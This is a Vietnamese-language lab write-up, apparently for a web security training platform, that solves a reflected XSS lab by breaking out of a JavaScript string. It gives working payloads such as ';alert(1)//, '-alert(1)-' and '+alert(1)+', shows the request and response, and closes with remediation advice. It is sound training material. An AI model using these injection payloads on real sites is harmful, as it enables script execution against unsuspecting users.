# Lab: Reflected XSS into a JavaScript string with angle brackets HTML encoded

## Objective
Khai thác thành công lỗ hổng Reflected XSS bằng kỹ thuật bẻ gãy ranh giới chuỗi JavaScript (`JavaScript String Breakout`), vượt qua cơ chế mã hóa dấu ngoặc nhọn `< >` để thực thi câu lệnh `alert(1)`.

---

## Approach

Quá trình điều tra và khai thác tuân thủ 4 bước chuẩn của chuyên gia kiểm thử xâm nhập:

### Bước 1: Thăm dò bề mặt & Nhận diện điểm phản xạ (Canary Probing)
- Gửi chuỗi nhận diện độc nhất `anhdung` vào thanh tìm kiếm:
  `GET /?search=anhdung HTTP/1.1`
- Sử dụng DevTools (`Ctrl + F`) quét toàn bộ mã nguồn và phát hiện chuỗi phản xạ tại **2 vị trí**:
  1. **Vị trí 1 (HTML Body Context)**: Nằm giữa thẻ `<h1>`:
     ```html
     <h1>0 search results for 'anhdung'</h1>
     ```
  2. **Vị trí 2 (JavaScript String Context)**: Nằm bên trong thẻ `<script>` dưới dạng giá trị gán cho biến `searchTerms`:
     ```html
     <script>
         var searchTerms = 'anhdung';
         document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
     </script>
     ```

### Bước 2: Kiểm tra bộ lọc phòng thủ (Filter Fuzzing)
- Thử gửi chuỗi ký tự điều khiển: `anhdung<>"'`
- Kết quả kiểm tra tại Vị trí 2 trong thẻ `<script>`:
  - Cặp dấu `<` và `>` bị biến thành `&lt;` và `&gt;` $\rightarrow$ Không thể dùng kỹ thuật đóng thẻ script `</script><script>alert(1)</script>`.
  - **Dấu nháy đơn `'` được in ra nguyên vẹn 100%, không hề bị bọc dấu gạch chéo ngược `\` (`\'`)**.

### Bước 3: Phân tích Ngữ cảnh & Chiến thuật khai thác (JS String Breakout)
- Vì dữ liệu nằm lọt thỏm giữa hai dấu nháy đơn `'...'` của JavaScript:
  ```javascript
  var searchTerms = '[PAYLOAD]';
  ```
- Ta sử dụng kỹ thuật **Thoát chuỗi (String Breakout)**:
  1. Dùng dấu nháy đơn `'` đầu tiên để đóng chuỗi giá trị của biến `searchTerms`.
  2. Dùng dấu chấm phẩy `;` để kết thúc câu lệnh gán biến.
  3. Chèn câu lệnh độc hại của ta: `alert(1)`.
  4. Dùng cặp dấu gạch chéo `//` (Single-line comment) để biến toàn bộ phần đuôi còn sót lại (`';`) thành chú thích vô hại, tránh lỗi cú pháp `SyntaxError`.

---

## Step-by-Step Solution

1. Truy cập vào trang web của bài lab.
2. Tại thanh tìm kiếm, nhập payload khai thác:
   ```text
   ';alert(1)//
   ```
3. Nhấn **Search** (hoặc phím `Enter`).
4. Bức thư HTTP Request gửi đi:
   ```http
   GET /?search=%27%3Balert(1)%2F%2F HTTP/1.1
   Host: [lab-id].web-security-academy.net
   ```
5. Phản hồi từ máy chủ (HTTP Response) in payload vào khối script:
   ```html
   <script>
       var searchTerms = '';alert(1)//';
       document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
   </script>
   ```
6. Trình duyệt thực thi khối script theo thứ tự:
   - Dòng lệnh 1: `var searchTerms = '';` (gán chuỗi rỗng hợp lệ).
   - Dòng lệnh 2: `alert(1)` (thực thi câu lệnh độc hại $\rightarrow$ hộp thoại bật lên).
   - Dòng lệnh 3: `//';` (chú thích bị bỏ qua).
7. Bài lab được giải quyết thành công (**Solved**).

---

## Alternative Payloads (Các biến thể nâng cao)

Trong trường hợp bộ lọc chặn dấu chấm phẩy `;` hoặc dấu comment `//`, ta có thể dùng các toán tử biểu thức JavaScript để nối chuỗi mà không cần kết thúc câu lệnh:

1. **Biến thể toán tử trừ (`-`)**:
   ```text
   '-alert(1)-'
   ```
   *Kết quả sinh ra*:
   ```javascript
   var searchTerms = '' - alert(1) - '';
   ```
   *Cơ chế*: Trình duyệt buộc phải tính toán giá trị của `alert(1)` trước để thực hiện phép trừ số học $\rightarrow$ Mã độc thực thi ngay lập tức mà không cần dùng `;` hay `//`.

2. **Biến thể toán tử cộng (`+`)**:
   ```text
   '+alert(1)+'
   ```
   *Cơ chế*: Tương tự toán tử trừ, trình duyệt gọi `alert(1)` để thực hiện phép nối chuỗi.

---

## Why It Works & Remediation

### Tại sao khai thác thành công?
- Ứng dụng chỉ quan tâm mã hóa HTML Entities (`&lt; &gt;`), đây là cơ chế dành riêng cho ngữ cảnh HTML Body.
- Khi đưa dữ liệu vào JavaScript Context, HTML Encoding hoàn toàn vô nghĩa đối với công cụ phân tích cú pháp JavaScript (JS Engine).
- Việc thiếu cơ chế bọc ký tự thoát (`\`) cho dấu nháy đơn cho phép kẻ tấn công phá vỡ tính toàn vẹn của chuỗi dữ liệu và biến nó thành câu lệnh thực thi.

### Biện pháp phòng thủ chuẩn (Remediation)
- Khi in dữ liệu người dùng vào khối JavaScript:
  1. Tránh chèn trực tiếp dữ liệu động vào mã nguồn inline JavaScript. Thay vào đó, hãy lưu dữ liệu dưới dạng JSON an toàn hoặc nhét vào thuộc tính `data-*` của HTML rồi dùng `JSON.parse()` hoặc `element.dataset` để đọc.
  2. Nếu bắt buộc phải chèn vào chuỗi JavaScript, phải sử dụng cơ chế **JavaScript String Unicode Escaping** (ví dụ ký tự `'` phải được mã hóa thành `\u0027` hoặc `\'`).
